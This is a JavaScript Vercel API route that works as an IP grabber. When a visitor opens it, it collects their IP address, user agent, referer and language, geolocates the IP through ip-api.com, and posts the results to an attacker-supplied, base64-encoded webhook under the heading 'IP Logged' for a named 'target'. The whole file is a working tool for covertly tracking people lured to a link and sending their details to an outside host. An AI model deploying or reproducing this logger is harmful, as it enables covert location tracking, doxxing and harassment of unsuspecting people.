// Vercel API Route: /api/ip-log
// POST /api/ip-log { w: <base64 webhook>, n: <name> } → logs IP, returns 200
module.exports = async (req, res) => {
  if (req.method === 'OPTIONS') {
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
    return res.status(204).end();
  }

  res.setHeader('Access-Control-Allow-Origin', '*');

  let rawW, label;
  if (req.method === 'POST') {
    // Manually parse JSON body
    let body = {};
    try {
      const chunks = [];
      for await (const chunk of req) chunks.push(chunk);
      const raw = Buffer.concat(chunks).toString();
      body = JSON.parse(raw || '{}');
    } catch (e) { body = {}; }
    rawW = body.w;
    label = body.n;
  } else {
    rawW = req.query.w;
    label = req.query.n;
  }

  // Decode Base64 webhook URL
  let webhookUrl;
  try {
    webhookUrl = Buffer.from(rawW, 'base64url').toString('utf8');
  } catch (e) {
    webhookUrl = rawW;
  }

  if (!webhookUrl) {
    return res.redirect(302, '/?error=no_webhook');
  }

  const name = decodeURIComponent(label || 'target');
  const ip = (req.headers['x-forwarded-for'] || '').split(',')[0].trim()
    || req.headers['x-real-ip']
    || 'unknown';

  const userAgent = req.headers['user-agent'] || 'unknown';
  const referer = req.headers['referer'] || req.headers['referrer'] || 'direct';
  const country = req.headers['cf-ipcountry'] || '??';
  const acceptLang = req.headers['accept-language'] || 'unknown';
  const timestamp = new Date().toISOString();

  let browser = 'Unknown';
  let os = 'Unknown';
  const ua = userAgent.toLowerCase();
  if (ua.includes('firefox')) browser = 'Firefox';
  else if (ua.includes('edg')) browser = 'Edge';
  else if (ua.includes('chrome')) browser = 'Chrome';
  else if (ua.includes('safari')) browser = 'Safari';
  else if (ua.includes('opera') || ua.includes('opr')) browser = 'Opera';

  if (ua.includes('windows')) os = 'Windows';
  else if (ua.includes('mac os')) os = 'macOS';
  else if (ua.includes('linux')) os = 'Linux';
  else if (ua.includes('android')) os = 'Android';
  else if (ua.includes('iphone') || ua.includes('ipad')) os = 'iOS';

  let city = '??', region = '??', org = '??';
  try {
    const geoRes = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,regionName,city,org,isp`);
    if (geoRes.ok) {
      const geo = await geoRes.json();
      if (geo.status === 'success') {
        city = geo.city || '??';
        region = geo.regionName || '??';
        org = geo.org || geo.isp || '??';
      }
    }
  } catch (e) {}

  const embed = {
    title: `🎣 IP Logged — ${name}`,
    color: 0xff0000,
    fields: [
      { name: '🌐 IP Address', value: `\`${ip}\``, inline: true },
      { name: '📍 Location', value: `${city}, ${region} [${country}]`, inline: true },
      { name: '🏢 ISP / Org', value: org.length > 100 ? org.slice(0, 97) + '...' : org, inline: false },
      { name: '💻 OS', value: os, inline: true },
      { name: '🧭 Browser', value: browser, inline: true },
      { name: '🌐 Language', value: acceptLang.split(',')[0], inline: true },
      { name: '🔗 Referer', value: referer.length > 200 ? referer.slice(0, 197) + '...' : referer, inline: false },
      { name: '📱 User Agent', value: userAgent.length > 250 ? userAgent.slice(0, 247) + '...' : userAgent, inline: false },
    ],
    footer: { text: 'IP Logger © tuffcats' },
    timestamp: timestamp,
  };

  try {
    await fetch(webhookUrl, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username: 'tuffcats',
        avatar_url: 'https://cdn-icons-png.flaticon.com/512/2917/2917995.png',
        embeds: [embed],
      }),
    });
  } catch (e) {}

  res.status(200).json({ ok: true });
};
